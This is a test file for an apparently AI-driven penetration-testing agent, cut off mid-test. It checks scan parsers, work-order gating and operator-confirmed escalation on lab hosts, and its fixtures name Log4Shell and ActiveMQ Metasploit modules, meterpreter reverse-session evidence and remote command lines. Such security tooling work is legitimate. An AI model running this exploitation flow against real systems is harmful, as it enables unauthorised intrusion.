from pathlib import Path

import pytest

from agent.core.models import ToolOutput
from agent.core.observer import apply_control_payload, apply_flow_judgements, observe_tool_output, refresh_state_derived_fields
from agent.core.parsers import (
    attach_request_context,
    parse_curl_headers,
    parse_enum4linux,
    parse_masscan,
    parse_host_discovery,
    parse_local_tool,
    parse_netexec,
    parse_metasploit_exploit,
    parse_metasploit_check,
    parse_metasploit_info,
    parse_nuclei,
    parse_nikto,
    parse_ffuf,
    parse_gobuster,
    parse_nmap_xml,
    parse_nmap_text,
    parse_smbclient,
    parse_whatweb,
    parse_rustscan,
    parse_tool_output,
    parse_credential_candidates,
)
from agent.core.run_state import AttackPathRecord, ControlProofAttempt, RunIntent, RunState, ServiceFinding, TargetCandidate, ToolObservation, VulnerabilityHypothesis
from agent.core.targets import format_candidate_table, score_candidates, select_target
from agent.core.work_orders import pending_discovery_work_orders, work_order_rows
from agent.core.orchestrator import _attack_surface_branch_candidates, _mandatory_work_order_feedback, _should_offer_control_strategy_branch


def test_parse_nmap_windows_services_fixture() -> None:
    text = Path("tests/fixtures/nmap_windows_services.txt").read_text(encoding="utf-8")
    findings = parse_nmap_text(text)
    services = [item for item in findings if getattr(item, "port", None)]

    assert {service.port for service in services} == {80, 445, 3389, 5985, 8161, 61616}
    activemq = next(service for service in services if service.port == 61616)
    assert activemq.product == "ActiveMQ OpenWire transport"
    assert activemq.version == "5.18.2"


def test_nmap_host_discovery_text_output_emits_target_candidate() -> None:
    findings = parse_tool_output(
        "nmap_host_discovery",
        "Starting Nmap 7.98\nNmap scan report for 10.134.87.142\nHost is up (0.00041s latency).\n",
        "",
    )

    assert findings[0]["type"] == "target_candidate"
    assert findings[0]["host"] == "10.134.87.142"


def test_parse_nmap_service_scan_windows_realistic_fixture() -> None:
    text = Path("tests/fixtures/nmap_service_scan_windows.txt").read_text(encoding="utf-8")
    findings = parse_nmap_text(text)
    services = [item for item in findings if getattr(item, "port", None)]

    assert {service.port for service in services} == {80, 445, 3389, 5985, 8161, 61616}
    http = next(service for service in services if service.port == 80)
    assert http.product == "Microsoft IIS httpd"
    assert http.version == "10.0"
    activemq = next(service for service in services if service.port == 61616)
    assert activemq.service == "apachemq"
    assert activemq.product == "ActiveMQ OpenWire transport"
    assert activemq.version == "5.18.2"


def test_parse_nmap_xml_prefers_structured_output() -> None:
    findings = parse_nmap_xml(
        """<?xml version="1.0"?>
<nmaprun>
  <host>
    <status state="up"/>
    <address addr="192.168.78.130" addrtype="ipv4"/>
    <ports>
      <port protocol="tcp" portid="61616">
        <state state="open"/>
        <service name="apachemq" product="ActiveMQ OpenWire transport" version="5.18.2"/>
      </port>
    </ports>
  </host>
</nmaprun>
"""
    )

    assert findings[0]["type"] == "target_candidate"
    assert findings[1]["type"] == "service"
    assert findings[1]["host"] == "192.168.78.130"
    assert findings[1]["port"] == 61616
    assert findings[1]["product"] == "ActiveMQ OpenWire transport"


def test_observer_updates_state_with_l1_only_until_l2_judgement() -> None:
    text = Path("tests/fixtures/nmap_windows_services.txt").read_text(encoding="utf-8")
    findings = []
    for item in parse_nmap_text(text):
        from dataclasses import asdict

        payload = asdict(item)
        payload["type"] = "service" if hasattr(item, "port") else "target_candidate"
        findings.append(payload)

    state = RunState(
        run_id="test",
        intent=RunIntent(mode="safe_recon", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    output = ToolOutput(
        tool_id="nmap_service_scan",
        command=("nmap",),
        status="success",
        returncode=0,
        stdout=text,
        stderr="",
        started_at="start",
        ended_at="end",
        parsed_findings=tuple(findings),
        summary=text,
    )

    observe_tool_output(state, output)

    assert len([service for service in state.services if service.state == "open"]) == 6
    assert state.summary.l1_discovery is True
    assert state.summary.l2_hypothesis is False

    apply_control_payload(
        state,
        {
            "action": "continue",
            "reason": "Analyst judged the SMB/RDP/WinRM services and queued no immediate CVE.",
            "service_judgements": [
                {
                    "id": "l2:192.168.78.130:445",
                    "target": "192.168.78.130",
                    "port": 445,
                    "service": "microsoft-ds",
                    "status": "no_clear_hypothesis",
                    "rationale": "SMB is exposed and needs bounded enumeration, but the scan alone is not L3.",
                    "evidence": ["445/tcp open microsoft-ds"],
                }
            ],
        },
    )

    assert state.summary.l2_hypothesis is True


def test_control_payload_can_write_model_generated_hypotheses() -> None:
    state = RunState(
        run_id="test",
        intent=RunIntent(mode="safe_recon", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )

    action = apply_control_payload(
        state,
        {
            "action": "continue",
            "reason": "Evidence supports a plausible web-management hypothesis.",
            "hypotheses": [
                {
                    "id": "model-hyp-1",
                    "target": "192.168.78.130",
                    "service": "http:8161",
                    "title": "Web management surface warrants follow-up",
                    "severity": "medium",
                    "rationale": "The model inferred this from the observed web surface and headers.",
                    "evidence": ["httpx output", "curl headers"],
                    "status": "hypothesis",
                }
            ],
        },
    )

    assert action == "continue"
    assert state.last_control_reason == "Evidence supports a plausible web-management hypothesis."
    assert len(state.hypotheses) == 1
    assert state.hypotheses[0].title == "Web management surface warrants follow-up"


def test_control_payload_model_evidence_judgement_sets_command_primitive_then_l4_after_direction() -> None:
    state = RunState(
        run_id="test",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="CVE-2021-44228",
            target="192.168.78.130",
            service="tcp:8080",
            title="Log4Shell",
            cve="CVE-2021-44228",
            status="validated",
        )
    )
    state.attack_surface_focus = {"target": "192.168.78.130", "service": "tcp:8080", "cve": "CVE-2021-44228"}
    state.attack_surface_selection_confirmed = True

    apply_control_payload(
        state,
        {
            "action": "continue",
            "reason": "The latest tool output shows a real target session.",
            "evidence_judgements": [
                {
                    "id": "judge-l4-session",
                    "level": "l4_control",
                    "status": "achieved",
                    "target": "192.168.78.130",
                    "service": "tcp:8080",
                    "cve": "CVE-2021-44228",
                    "summary": "Session output shows Administrator on WIN-TARGET-01 via the selected exploit.",
                    "evidence": ["Type: meterpreter windows; Info: Administrator @ WIN-TARGET-01"],
                    "evidence_refs": ["tool:metasploit_session_list", "artifacts/raw-session.txt"],
                    "evidence_source": "metasploit_session",
                    "target_side_evidence": True,
                    "confidence": "high",
                }
            ],
        },
    )

    assert state.summary.command_primitive is True
    assert state.summary.l4_control is False
    assert state.model_evidence_judgements[-1].accepted is True
    assert _should_offer_control_strategy_branch(state) is True
    state.operator_control_strategy = {"id": "feedback_session_first"}
    state.operator_control_strategy_confirmed = True
    refresh_state_derived_fields(state)
    assert state.summary.l4_control is True
    assert state.summary.l5_impact is True


def test_generic_llm_analyst_evidence_judgement_can_feed_l4_after_direction_without_tool_specific_parser() -> None:
    state = RunState(
        run_id="test",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="custom-rce",
            target="192.168.78.130",
            service="tcp:8080",
            title="Custom RCE path",
            status="validated",
        )
    )
    state.attack_surface_focus = {"target": "192.168.78.130", "service": "tcp:8080", "id": "custom-rce"}
    state.attack_surface_selection_confirmed = True
    finding = {
        "type": "evidence_judgement",
        "source": "llm_tool_output_analyst",
        "tool_id": "custom_probe_runner",
        "level": "l4_control",
        "status": "achieved",
        "target": "192.168.78.130",
        "service": "tcp:8080",
        "summary": "The helper returned target-side whoami output.",
        "evidence": ["WIN-TARGET-01\\Administrator"],
        "evidence_refs": ["tool:custom_probe_runner", "artifacts/raw-custom.txt"],
        "evidence_source": "target_command_output",
        "target_side_evidence": True,
    }

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="custom_probe_runner",
            command=("custom",),
            status="success",
            returncode=0,
            stdout="WIN-TARGET-01\\Administrator",
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=(finding,),
            summary="custom helper returned remote output",
            artifact_paths=("artifacts/raw-custom.txt",),
        ),
    )

    assert state.summary.command_primitive is True
    assert state.summary.l4_control is False
    assert state.model_evidence_judgements[-1].source == "llm_tool_output_analyst"
    state.operator_control_strategy = {"id": "feedback_session_first"}
    state.operator_control_strategy_confirmed = True
    refresh_state_derived_fields(state)
    assert state.summary.l4_control is True


def test_flow_judgement_can_advance_command_primitive_without_tool_parser() -> None:
    state = RunState(
        run_id="test",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )

    apply_flow_judgements(
        state,
        {
            "flow_judgements": [
                {
                    "id": "flow-primitive",
                    "decision_kind": "observation_transition",
                    "decision": "advance",
                    "status": "supported",
                    "phase": "rce_confirmation",
                    "target": "192.168.78.130",
                    "service": "tcp:8080",
                    "focus_alignment": "on_focus",
                    "reason": "The flow judge accepted target-origin command proof.",
                    "level": "command_primitive",
                    "evidence": ["target callback contained command marker"],
                    "confidence": "high",
                }
            ]
        },
    )

    assert state.summary.command_primitive is True
    assert state.flow_judgements[-1].decision == "advance"
    assert state.flow_judgements[-1].level == "command_primitive"


def test_model_l5_evidence_implies_command_primitive_for_branching() -> None:
    state = RunState(
        run_id="test",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="CVE-2021-44228",
            target="192.168.78.130",
            service="tcp:8080",
            title="Log4Shell",
            cve="CVE-2021-44228",
            status="validated",
        )
    )
    state.attack_surface_focus = {"target": "192.168.78.130", "service": "tcp:8080", "cve": "CVE-2021-44228"}
    state.attack_surface_selection_confirmed = True

    apply_control_payload(
        state,
        {
            "evidence_judgements": [
                {
                    "id": "judge-l5-calc",
                    "level": "l5_impact",
                    "status": "achieved",
                    "target": "192.168.78.130",
                    "service": "tcp:8080",
                    "cve": "CVE-2021-44228",
                    "summary": "Operator visually confirmed calc.exe opened via the selected Log4j exploit path.",
                    "evidence": ["operator visual confirmation: calc.exe opened on WIN-TARGET-01"],
                    "evidence_source": "operator_visual_confirmation",
                    "target_side_evidence": True,
                    "confidence": "high",
                }
            ],
        },
    )

    assert state.summary.command_primitive is True
    assert state.summary.l5_impact is False
    assert state.summary.l4_control is False
    assert _should_offer_control_strategy_branch(state) is True
    state.operator_control_strategy = {"id": "command_primitive_then_impact"}
    state.operator_control_strategy_confirmed = True
    refresh_state_derived_fields(state)
    assert state.summary.l5_impact is False
    state.operator_impact_goal = {"id": "custom_operator_objective", "objective": "open calculator"}
    state.operator_impact_goal_confirmed = True
    refresh_state_derived_fields(state)
    assert state.summary.l5_impact is True


def test_model_l5_evidence_with_matching_log4j_cve_is_not_rejected_by_listener_ports() -> None:
    state = RunState(
        run_id="test",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="10.134.86.53"),
        selected_target="10.134.86.53",
        phase="impact_validation",
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="CVE-2021-44228",
            target="10.134.86.53",
            service="tcp:8080",
            title="Log4Shell",
            cve="CVE-2021-44228",
            status="validated",
        )
    )
    state.attack_surface_focus = {
        "target": "10.134.86.53",
        "service": "tcp:8080",
        "cve": "CVE-2021-44228",
        "title": "Intentional Log4Shell (CVE-2021-44228) lab marker on HTTP 8080",
    }
    state.attack_surface_selection_confirmed = True
    state.operator_control_strategy = {"id": "command_primitive_then_impact"}
    state.operator_control_strategy_confirmed = True
    state.operator_impact_goal = {"id": "custom_operator_objective", "objective": "open calc.exe"}
    state.operator_impact_goal_confirmed = True

    apply_control_payload(
        state,
        {
            "action": "continue",
            "reason": "calc.exe was launched through the selected Log4Shell exploit chain.",
            "evidence_judgements": [
                {
                    "id": "judge-log4shell-calc",
                    "level": "l5_impact",
                    "status": "achieved",
                    "target": "10.134.86.53",
                    "service": "tcp:8080",
                    "cve": "CVE-2021-44228",
                    "summary": "calc.exe was launched on the selected Log4Shell target through the meterpreter session.",
                    "evidence": [
                        "sessions -c \"cmd.exe /c start calc.exe\" 2 ran successfully on meterpreter session 2",
                        "Tunnel: 192.168.78.129:4444 -> 10.134.86.53:51018",
                    ],
                    "evidence_refs": ["tool:metasploit_session_action", "artifacts/raw-session-action.txt"],
                    "evidence_source": "metasploit_session",
                    "target_side_evidence": True,
                    "confidence": "high",
                }
            ],
        },
    )

    assert state.model_evidence_judgements[-1].accepted is True
    assert state.summary.command_primitive is True
    assert state.summary.l5_impact is True
    assert state.summary.l4_control is False


def test_control_report_with_evidence_judgement_records_l5_after_operator_impact_goal() -> None:
    state = RunState(
        run_id="test",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="10.134.86.53"),
        selected_target="10.134.86.53",
        phase="impact_validation",
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="CVE-2021-44228",
            target="10.134.86.53",
            service="tcp:8080",
            title="Log4Shell",
            cve="CVE-2021-44228",
            status="validated",
        )
    )
    state.attack_surface_focus = {
        "target": "10.134.86.53",
        "service": "tcp:8080",
        "cve": "CVE-2021-44228",
    }
    state.attack_surface_selection_confirmed = True
    apply_control_payload(
        state,
        {
            "evidence_judgements": [
                {
                    "id": "judge-l4-session",
                    "level": "l4_control",
                    "status": "achieved",
                    "target": "10.134.86.53",
                    "service": "tcp:8080",
                    "cve": "CVE-2021-44228",
                    "summary": "Meterpreter session returned target-side command output through the selected Log4Shell path.",
                    "evidence": ["Meterpreter session 2 returned ipconfig from 10.134.86.53"],
                    "evidence_source": "metasploit_session",
                    "target_side_evidence": True,
                }
            ],
        },
    )
    state.operator_control_strategy = {"id": "command_primitive_then_impact"}
    state.operator_control_strategy_confirmed = True
    state.operator_impact_goal = {"id": "custom_operator_objective", "objective": "write an L5 proof file"}
    state.operator_impact_goal_confirmed = True
    refresh_state_derived_fields(state)
    assert state.summary.l5_impact is False

    apply_control_payload(
        state,
        {
            "action": "report",
            "reason": (
                "Full-lab objective complete: L4 feedback-capable control achieved via Meterpreter session 2, "
                "and L5 observed impact achieved by writing and reading C:\\impact\\L5-PROOF.txt on the target."
            ),
            "evidence_judgements": [
                {
                    "id": "judge-l5-file",
                    "level": "l5_impact",
                    "status": "achieved",
                    "target": "10.134.86.53",
                    "service": "tcp:8080",
                    "cve": "CVE-2021-44228",
                    "summary": "The operator-selected file impact was written and read back on the target.",
                    "evidence": ["C:\\impact\\L5-PROOF.txt was written and read back on WIN-TARGET-01"],
                    "evidence_source": "target_readback",
                    "target_side_evidence": True,
                }
            ],
        },
    )

    assert state.summary.command_primitive is True
    assert state.summary.l5_impact is True
    assert state.model_evidence_judgements[-1].accepted is True


def test_model_evidence_judgement_accepts_cross_service_l4_when_llm_judges_it() -> None:
    state = RunState(
        run_id="test",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    state.attack_surface_focus = {"target": "192.168.78.130", "service": "tcp:8080", "cve": "CVE-2021-44228"}
    state.attack_surface_selection_confirmed = True

    apply_control_payload(
        state,
        {
            "evidence_judgements": [
                {
                    "id": "bad-winrm-l4",
                    "level": "l4_control",
                    "status": "achieved",
                    "target": "192.168.78.130",
                    "service": "winrm",
                    "summary": "netexec winrm returned whoami output.",
                    "evidence": ["WINRM 192.168.78.130 5985 WIN-TARGET-01 Executed command: whoami"],
                    "evidence_source": "target_command_output",
                    "target_side_evidence": True,
                }
            ],
        },
    )

    assert state.summary.command_primitive is True
    assert state.summary.l4_control is False
    assert state.model_evidence_judgements[-1].accepted is True


def test_model_evidence_judgement_rejects_local_only_pseudo_proof() -> None:
    state = RunState(
        run_id="test",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )

    apply_control_payload(
        state,
        {
            "evidence_judgements": [
                {
                    "id": "bad-local-proof",
                    "level": "l4_control",
                    "status": "achieved",
                    "target": "192.168.78.130",
                    "summary": "A Kali local shell printed PWNED into a local report.",
                    "evidence": ["Kali local shell wrote evidence_summary.txt"],
                    "evidence_source": "kali_local_shell",
                    "target_side_evidence": False,
                }
            ]
        },
    )

    assert state.summary.command_primitive is False
    assert state.summary.l4_control is False
    assert state.model_evidence_judgements[-1].accepted is False
    assert "Kali-local output" in state.model_evidence_judgements[-1].rejection_reason


def test_model_evidence_judgement_rejects_class_fetch_only_as_command_primitive() -> None:
    state = RunState(
        run_id="test",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )

    apply_control_payload(
        state,
        {
            "evidence_judgements": [
                {
                    "id": "bad-class-fetch-proof",
                    "level": "command_primitive",
                    "status": "achieved",
                    "target": "192.168.78.130",
                    "service": "tcp:8080",
                    "summary": "HTTP server saw GET /Exploit.class from the target.",
                    "evidence": ["192.168.78.130 GET /Exploit.class"],
                    "evidence_source": "payload_fetch",
                    "target_side_evidence": True,
                }
            ]
        },
    )

    assert state.summary.command_primitive is False
    assert state.model_evidence_judgements[-1].accepted is False
    assert "payload_fetch evidence" in state.model_evidence_judgements[-1].rejection_reason


def test_multiple_candidates_require_selection() -> None:
    candidates = [
        TargetCandidate(host="192.168.78.130", open_ports=[61616], services=["activemq"]),
        TargetCandidate(host="192.168.78.131", open_ports=[80], services=["http"]),
    ]
    scored = score_candidates(candidates)

    with pytest.raises(ValueError, match="Multiple target candidates"):
        select_target(scored, require_confirmation=True)

    assert select_target(scored, requested="192.168.78.130", require_confirmation=True) == "192.168.78.130"


def test_fast_port_parsers_emit_services_and_candidates() -> None:
    rustscan = parse_rustscan("Open 192.168.78.130:61616\n")
    masscan = parse_masscan("Discovered open port 445/tcp on 192.168.78.130\n")

    assert any(item["type"] == "service" and item["port"] == 61616 for item in rustscan)
    assert any(item["type"] == "target_candidate" and item["host"] == "192.168.78.130" for item in rustscan)
    assert any(item["type"] == "service" and item["port"] == 445 for item in masscan)
    assert any(item["type"] == "target_candidate" and item["host"] == "192.168.78.130" for item in masscan)


def test_rustscan_embedded_nmap_summary_preserves_service_labels() -> None:
    text = """
Open 192.168.78.130:8080
Open 192.168.78.130:61616
Nmap scan report for 192.168.78.130
PORT      STATE SERVICE       REASON
8080/tcp  open  http-proxy    syn-ack ttl 128
61616/tcp open  unknown       syn-ack ttl 128
"""
    findings = parse_rustscan(text)

    service_8080 = next(item for item in findings if item.get("type") == "service" and item.get("port") == 8080)
    candidate_8080 = next(item for item in findings if item.get("type") == "target_candidate" and 8080 in item.get("open_ports", []))

    assert service_8080["service"] == "http-proxy"
    assert service_8080["source"] == "rustscan_nmap_summary"
    assert "http-proxy" in candidate_8080["services"]


def test_open_http_like_port_creates_mandatory_fingerprint_work_orders() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="service_enumeration",
    )
    rustscan_text = """
Open 192.168.78.130:8080
Nmap scan report for 192.168.78.130
PORT     STATE SERVICE    REASON
8080/tcp open  http-proxy syn-ack ttl 128
"""
    observe_tool_output(
        state,
        ToolOutput(
            tool_id="rustscan_fast_ports",
            command=("rustscan",),
            status="success",
            returncode=0,
            stdout=rustscan_text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(parse_rustscan(rustscan_text)),
            summary=rustscan_text,
            request_arguments={"target": "192.168.78.130"},
        ),
    )

    orders = pending_discovery_work_orders(state)
    assert any(order.kind == "service_fingerprint" and order.port == 8080 for order in orders)
    assert any(order.kind == "http_fingerprint" and order.port == 8080 for order in orders)

    blocked = _mandatory_work_order_feedback(
        state,
        tool_id="metasploit_check",
        arguments={"module": "exploit/example", "target": "192.168.78.130", "rport": 61616},
    )
    allowed = _mandatory_work_order_feedback(
        state,
        tool_id="nmap_service_scan",
        arguments={"target": "192.168.78.130", "ports": "8080", "service_detection": True},
    )

    assert blocked is not None
    assert blocked["type"] == "mandatory_work_order_required"
    assert any(item["port"] == 8080 for item in blocked["pending_work_orders"])
    assert allowed is None


def test_repeated_http_timeout_parks_http_fingerprint_work_order() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="service_enumeration",
    )
    state.services.append(
        ServiceFinding(
            host="192.168.78.130",
            port=8080,
            protocol="tcp",
            state="open",
            service="http-proxy",
            source="nmap",
        )
    )
    for tool_id in ("whatweb_fingerprint", "curl_http_probe"):
        observe_tool_output(
            state,
            ToolOutput(
                tool_id=tool_id,
                command=(tool_id,),
                status="failed" if tool_id == "curl_http_probe" else "success",
                returncode=28 if tool_id == "curl_http_probe" else 0,
                stdout="",
                stderr="curl: (28) Operation timed out after 15000 milliseconds",
                started_at="start",
                ended_at="end",
                parsed_findings=(
                    {
                        "type": "service_l2_judgement",
                        "target": "192.168.78.130",
                        "port": 8080,
                        "service": "tcp:8080",
                        "status": "needs_more_fingerprint",
                        "rationale": "HTTP probe timed out.",
                        "evidence": ["Operation timed out"],
                    },
                ),
                summary="ERROR Opening: http://192.168.78.130:8080/ - Net::ReadTimeout",
                request_arguments={"url": "http://192.168.78.130:8080/"},
            ),
        )

    orders = pending_discovery_work_orders(state)
    rows = work_order_rows(state, max_items=10)

    assert not any(order.kind == "http_fingerprint" and order.port == 8080 for order in orders)
    parked = next(order for order in rows if order["kind"] == "http_fingerprint" and order["port"] == 8080)
    assert parked["status"] == "parked"
    assert "do not infer a Log4j/JNDI CVE" in parked["reason"]
    assert any(order.kind == "hypothesis_synthesis" and order.port == 8080 for order in orders) is False
    assert state.summary.l3_validation is False


def test_bare_empty_http_response_does_not_satisfy_http_fingerprint_work_order() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="service_enumeration",
    )
    state.services.append(
        ServiceFinding(
            host="192.168.78.130",
            port=8080,
            protocol="tcp",
            state="open",
            service="http-proxy",
            source="nmap_xml",
        )
    )
    state.observations.append(
        ToolObservation(
            tool_id="curl_http_probe",
            status="success",
            summary="HTTP/1.1 200 OK\nContent-Length: 0",
            parsed_findings=(
                {
                    "type": "http_response",
                    "host": "192.168.78.130",
                    "port": 8080,
                    "status": "HTTP/1.1 200 OK",
                    "headers": {"content-length": "0"},
                },
            ),
            request_arguments={"url": "http://192.168.78.130:8080/"},
        )
    )

    orders = pending_discovery_work_orders(state)
    rows = work_order_rows(state, max_items=10)

    assert any(order.kind == "http_fingerprint" and order.port == 8080 for order in orders)
    pending = next(order for order in rows if order["kind"] == "http_fingerprint" and order["port"] == 8080)
    assert pending["status"] == "pending"


def test_repeated_bare_empty_http_response_parks_http_fingerprint_work_order() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="service_enumeration",
    )
    state.services.append(
        ServiceFinding(
            host="192.168.78.130",
            port=8080,
            protocol="tcp",
            state="open",
            service="http-proxy",
            source="nmap_xml",
        )
    )
    for _ in range(2):
        state.observations.append(
            ToolObservation(
                tool_id="curl_http_probe",
                status="success",
                summary="HTTP/1.1 200 OK\nContent-Length: 0",
                parsed_findings=(
                    {
                        "type": "http_response",
                        "host": "192.168.78.130",
                        "port": 8080,
                        "status": "HTTP/1.1 200 OK",
                        "headers": {"content-length": "0"},
                    },
                ),
                request_arguments={"url": "http://192.168.78.130:8080/"},
            )
        )

    orders = pending_discovery_work_orders(state)
    rows = work_order_rows(state, max_items=10)

    assert not any(order.kind == "http_fingerprint" and order.port == 8080 for order in orders)
    parked = next(order for order in rows if order["kind"] == "http_fingerprint" and order["port"] == 8080)
    assert parked["status"] == "parked"
    assert "do not infer a Log4j/JNDI CVE" in parked["reason"]


def test_http_fingerprint_work_order_allows_equivalent_deep_probe_tools() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="service_enumeration",
    )
    state.services.append(
        ServiceFinding(
            host="192.168.78.130",
            port=8080,
            protocol="tcp",
            state="open",
            service="http-proxy",
            source="nmap_xml",
        )
    )
    state.observations.append(
        ToolObservation(
            tool_id="nmap_scan",
            status="success",
            summary="full tcp discovery",
            request_arguments={"target": "192.168.78.130", "scan_profile": "full_tcp"},
        )
    )

    raw_get_allowed = _mandatory_work_order_feedback(
        state,
        tool_id="kali_bash_exec",
        arguments={
            "command": "printf 'GET / HTTP/1.0\\r\\nHost: 192.168.78.130\\r\\n\\r\\n' | nc -w 5 192.168.78.130 8080",
            "timeout_seconds": 10,
        },
    )
    deep_nmap_allowed = _mandatory_work_order_feedback(
        state,
        tool_id="nmap_scan",
        arguments={
            "target": "192.168.78.130",
            "ports": ["8080"],
            "scan_profile": "service_version",
            "extra_args": ["--version-all"],
        },
    )
    unrelated_blocked = _mandatory_work_order_feedback(
        state,
        tool_id="kali_bash_exec",
        arguments={"command": "whoami", "timeout_seconds": 10},
    )

    assert raw_get_allowed is None
    assert deep_nmap_allowed is None
    assert unrelated_blocked is not None
    assert unrelated_blocked["type"] == "mandatory_work_order_required"


def test_java_web_service_hypothesis_order_suggests_log4shell_validation() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="vulnerability_hypothesis",
    )
    state.services.append(
        ServiceFinding(
            host="192.168.78.130",
            port=8080,
            protocol="tcp",
            state="open",
            service="http",
            product="JBoss Enterprise Application Platform",
            source="nmap_xml",
        )
    )

    rows = work_order_rows(state, max_items=20)
    hypothesis_order = next(order for order in rows if order["kind"] == "hypothesis_synthesis" and order["port"] == 8080)

    assert "Log4j/JNDI-family L2 candidate" in hypothesis_order["reason"]
    assert "metasploit_module_run" in hypothesis_order["suggested_tools"]
    assert any(
        item["tool_id"] == "metasploit_module_run"
        and item["arguments"]["module"] == "auxiliary/scanner/http/log4shell_scanner"
        and item["arguments"]["target"] == "192.168.78.130"
        and item["arguments"]["rport"] == 8080
        for item in hypothesis_order["suggested_arguments"]
    )


def test_generic_http_proxy_label_does_not_suggest_log4shell_validation() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="vulnerability_hypothesis",
    )
    state.services.append(
        ServiceFinding(
            host="192.168.78.130",
            port=8080,
            protocol="tcp",
            state="open",
            service="http-proxy",
            banner="8080/tcp open http-proxy",
            source="nmap_xml",
        )
    )

    rows = work_order_rows(state, max_items=20)

    assert not any(order["kind"] == "hypothesis_synthesis" and order["port"] == 8080 for order in rows)


def test_deep_nmap_http_probe_satisfies_http_fingerprint_work_order() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="service_enumeration",
    )
    state.services.append(
        ServiceFinding(
            host="192.168.78.130",
            port=8080,
            protocol="tcp",
            state="open",
            service="http",
            product="JBoss Enterprise Application Platform",
            source="nmap_scan",
        )
    )
    state.observations.extend(
        [
            ToolObservation(
                tool_id="nmap_scan",
                status="success",
                summary="full tcp discovery",
                request_arguments={"target": "192.168.78.130", "scan_profile": "full_tcp"},
            ),
            ToolObservation(
                tool_id="nmap_scan",
                status="success",
                summary="8080/tcp open  http  JBoss Enterprise Application Platform",
                request_arguments={
                    "target": "192.168.78.130",
                    "ports": ["8080"],
                    "scan_profile": "service_version",
                    "extra_args": ["--version-all"],
                },
                parsed_findings=[
                    {
                        "type": "service",
                        "host": "192.168.78.130",
                        "port": 8080,
                        "protocol": "tcp",
                        "state": "open",
                        "service": "http",
                        "product": "JBoss Enterprise Application Platform",
                    }
                ],
            ),
        ]
    )

    pending = pending_discovery_work_orders(state, max_items=20)

    assert not [order for order in pending if order.kind == "http_fingerprint" and order.port == 8080]
    assert any(order.kind == "hypothesis_synthesis" and order.port == 8080 for order in pending)


def test_activemq_openwire_fingerprint_suggests_cve_46604_validation_and_branch_candidate() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="validation",
    )
    state.services.append(
        ServiceFinding(
            host="192.168.78.130",
            port=61616,
            protocol="tcp",
            state="open",
            service="apachemq",
            product="ActiveMQ OpenWire transport",
            version="5.18.2",
            source="nmap_xml",
        )
    )
    state.observations.append(
        ToolObservation(
            tool_id="nmap_scan",
            status="success",
            summary="full tcp discovery",
            request_arguments={"target": "192.168.78.130", "scan_profile": "full_tcp"},
        )
    )

    rows = work_order_rows(state, max_items=20)
    hypothesis_order = next(order for order in rows if order["kind"] == "hypothesis_synthesis" and order["port"] == 61616)
    candidates = _attack_surface_branch_candidates(state)

    assert "CVE-2023-46604" in hypothesis_order["reason"]
    assert any(
        item["tool_id"] == "metasploit_check"
        and item["arguments"]["module"] == "exploit/multi/misc/apache_activemq_rce_cve_2023_46604"
        and item["arguments"]["rport"] == 61616
        for item in hypothesis_order["suggested_arguments"]
    )
    assert any(item.get("cve") == "CVE-2023-46604" and item.get("service") == "tcp:61616" for item in candidates)


def test_generic_mqtt_amqp_labels_do_not_create_l3_or_hard_hypothesis_orders() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="validation",
    )
    state.services.extend(
        [
            ServiceFinding(host="192.168.78.130", port=1883, protocol="tcp", state="open", service="mqtt", source="nmap_xml"),
